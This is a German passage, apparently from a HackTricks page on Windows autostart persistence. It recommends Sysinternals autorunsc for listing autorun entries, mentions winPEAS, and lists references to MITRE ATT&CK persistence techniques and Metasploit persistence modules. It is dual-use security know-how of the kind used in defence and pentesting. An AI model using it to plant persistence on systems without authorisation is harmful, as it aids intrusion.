## SysInternals

Beachten Sie, dass alle Speicherorte, an denen Autoruns zu finden sind, **bereits von**[ **winpeas.exe**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/winPEAS/winPEASexe) durchsucht werden. Für eine **umfassendere Liste der automatisch ausgeführten** Dateien können Sie jedoch [autoruns ](https://docs.microsoft.com/en-us/sysinternals/downloads/autoruns)von Sysinternals verwenden:

```
autorunsc.exe -m -nobanner -a * -ct /accepteula
```

## <span class="translation-source-anchor" id="more"></span>Mehr

**Weitere Autoruns wie Registrierungseinträge finden Sie unter** [**https://www.microsoftpressstore.com/articles/article.aspx?p=2762082\&seqNum=2**](https://www.microsoftpressstore.com/articles/article.aspx?p=2762082&seqNum=2)<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Gängige Mechanismen zur Malware-Persistenz](https://resources.infosecinstitute.com/common-malware-persistence-mechanisms/#gref)
- [2] [MITRE ATT&CK T1547.001 – Autostart-Ausführung beim Starten oder Anmelden: Registrierungsschlüssel „Run“ / Autostartordner](https://attack.mitre.org/techniques/T1547/001/)
- [3] [MITRE ATT&CK T1037.001 – Initialisierungsskripts beim Starten oder Anmelden: Anmeldeskript (Windows)](https://attack.mitre.org/techniques/T1037/001/)
- [4] [Autoruns – Autostartkategorien (Problembehandlung mit den Windows-Sysinternals-Tools, 2. Auflage)](https://www.microsoftpressstore.com/articles/article.aspx?p=2762082&seqNum=2)
- [5] [Wie kann ich eine Startoption hinzufügen, die eine alternative Shell startet?](https://www.itprotoday.com/cloud-computing/how-can-i-add-boot-option-starts-alternate-shell)
- [6] [Metasploit-Rückblick 04.03.2026](https://www.rapid7.com/blog/post/pt-metasploit-wrap-up-04-03-2026)
- [7] [Metasploit-PR #21032 – windows/persistence/userinit_mpr_logon_script](https://github.com/rapid7/metasploit-framework/pull/21032)
- [8] [Microsoft Learn – Sicherheitskontexte für Aufgaben](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks)

{{#include ../../banners/hacktricks-training.md}}
